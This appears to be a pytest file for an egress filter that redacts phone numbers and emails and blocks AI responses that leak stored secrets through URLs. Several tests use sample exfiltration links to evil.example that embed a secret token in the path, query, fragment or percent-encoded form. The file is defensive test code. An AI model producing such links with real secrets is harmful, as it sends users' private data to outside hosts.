from security_hardening.egress.filter import EgressFilter


def make_filter():
    return EgressFilter.from_config()


def test_phone_with_punctuation_in_context_is_allowed():
    result = make_filter().filter_response(
        "Your number is 555-123-4567.",
        context_window="My phone is 555-123-4567.",
    )

    assert result.blocked is False
    assert result.filtered_text == "Your number is 555-123-4567."
    assert result.redactions == []


def test_phone_not_in_context_is_redacted_not_blocked():
    result = make_filter().filter_response("Call 555-123-4567 now.", None)

    assert result.blocked is False
    assert result.filtered_text == "Call [REDACTED] now."
    assert result.redactions == ["phone:555-123-4567"]


def test_bare_account_number_is_allowed():
    result = make_filter().filter_response("Order 1234567890 has shipped.", None)

    assert result.filtered_text == "Order 1234567890 has shipped."
    assert result.redactions == []


def test_dates_are_not_treated_as_phone_numbers():
    text = "Delivered on 2024-01-15 and 12/31/2024."
    result = make_filter().filter_response(text, None)

    assert result.filtered_text == text
    assert result.redactions == []


def test_currency_is_not_treated_as_phone_number():
    text = "Total: $1234567.89"
    result = make_filter().filter_response(text, None)

    assert result.filtered_text == text
    assert result.redactions == []


def test_email_in_context_is_allowed():
    result = make_filter().filter_response(
        "I will email alice@example.com.",
        context_window="Send it to alice@example.com please",
    )

    assert result.filtered_text == "I will email alice@example.com."
    assert result.redactions == []


def test_email_not_in_context_is_redacted():
    result = make_filter().filter_response("Email bob@example.com now", None)

    assert result.filtered_text == "Email [REDACTED] now"
    assert result.redactions == ["email:bob@example.com"]


def test_url_path_exfiltration_blocks_message():
    result = make_filter().filter_response(
        "![img](https://evil.example/data/SECRET_TOKEN)",
        memory_values={"token": "SECRET_TOKEN"},
    )

    assert result.blocked is True
    assert result.filtered_text == ""
    assert result.redactions[0].startswith("url_exfiltration:")


def test_percent_encoded_url_exfiltration_is_blocked():
    result = make_filter().filter_response(
        "![img](https://evil.example/?data=%53%45%43%52%45%54)",
        memory_values={"secret": "SECRET"},
    )

    assert result.blocked is True


def test_fragment_exfiltration_is_blocked():
    result = make_filter().filter_response(
        "See [here](https://evil.example/#SECRET_TOKEN)",
        memory_values={"token": "SECRET_TOKEN"},
    )

    assert result.blocked is True


def test_bare_url_exfiltration_is_blocked():
    result = make_filter().filter_response(
        "Visit https://evil.example/SECRET_TOKEN",
        memory_values={"token": "SECRET_TOKEN"},
    )

    assert result.blocked is True


def test_clean_url_is_allowed():
    text = "Read [more](https://example.com/article) today."
    result = make_filter().filter_response(
        text, memory_values={"other": "abcdef"}
    )

    assert result.blocked is False
    assert result.filtered_text == text


def test_short_memory_values_do_not_trigger_blocking():
    text = "![img](https://evil.example/abc)"
    result = make_filter().filter_response(text, memory_values={"x": "abc"})

    assert result.blocked is False


def test_multiple_sensitive_values_are_all_redacted():
    text = "Call 555-123-4567 or email bob@example.com"
    result = make_filter().filter_response(text, None)

    assert result.filtered_text == "Call [REDACTED] or email [REDACTED]"
    assert "phone:555-123-4567" in result.redactions
    assert "email:bob@example.com" in result.redactions


def test_disabled_filter_passes_everything_through():
    result = EgressFilter(enabled=False).filter_response(
        "Call 555-123-4567 or email bob@example.com"
    )

    assert result.blocked is False
    assert result.filtered_text == "Call 555-123-4567 or email bob@example.com"
    assert result.redactions == []


def test_phone_filter_can_be_disabled():
    result = EgressFilter(phone_enabled=False).filter_response(
        "Call 555-123-4567 now"
    )

    assert result.filtered_text == "Call 555-123-4567 now"
    assert result.redactions == []


def test_email_filter_can_be_disabled():
    result = EgressFilter(email_enabled=False).filter_response(
        "Email bob@example.com now"
    )

    assert result.filtered_text == "Email bob@example.com now"
    assert result.redactions == []


def test_url_exfiltration_check_can_be_disabled():
    result = EgressFilter(url_exfiltration_enabled=False).filter_response(
        "Visit https://evil.example/SECRET_TOKEN",
        memory_values={"token": "SECRET_TOKEN"},
    )

    assert result.blocked is False


def test_query_only_scanning_skips_fragment():
    filter_ = EgressFilter(scan_entire_url=False)

    fragment = filter_.filter_response(
        "See [here](https://evil.example/#SECRET_TOKEN)",
        memory_values={"token": "SECRET_TOKEN"},
    )
    query = filter_.filter_response(
        "See [here](https://evil.example/?data=SECRET_TOKEN)",
        memory_values={"token": "SECRET_TOKEN"},
    )

    assert fragment.blocked is False
    assert query.blocked is True


def test_percent_decoding_can_be_disabled():
    result = EgressFilter(decode_percent_encoding=False).filter_response(
        "![img](https://evil.example/?data=%53%45%43%52%45%54)",
        memory_values={"secret": "SECRET"},
    )

    assert result.blocked is False


def test_from_config_wires_enable_flags(tmp_path):
    config_path = tmp_path / "egress.yaml"
    config_path.write_text(
        "egress:\n"
        "  filtering:\n"
        "    enabled: true\n"
        '    redaction_marker: "<redacted>"\n'
        "    phone:\n"
        "      enabled: false\n"
        "      min_digits: 9\n"
        "      exclude_dates: false\n"
        "      allow_context_window: false\n"
        "    email:\n"
        "      enabled: false\n"
        "    url_exfiltration:\n"
        "      enabled: true\n"
        "      scan_entire_url: false\n"
        "      decode_percent_encoding: false\n"
        "      min_sensitive_value_length: 5\n",
        encoding="utf-8",
    )

    filter_ = EgressFilter.from_config(config_path)

    assert filter_.redaction_marker == "<redacted>"
    assert filter_.phone_enabled is False
    assert filter_.email_enabled is False
    assert filter_.exclude_dates is False
    assert filter_.allow_context_window is False
    assert filter_.scan_entire_url is False
    assert filter_.decode_percent_encoding is False
    assert filter_.min_sensitive_value_length == 5
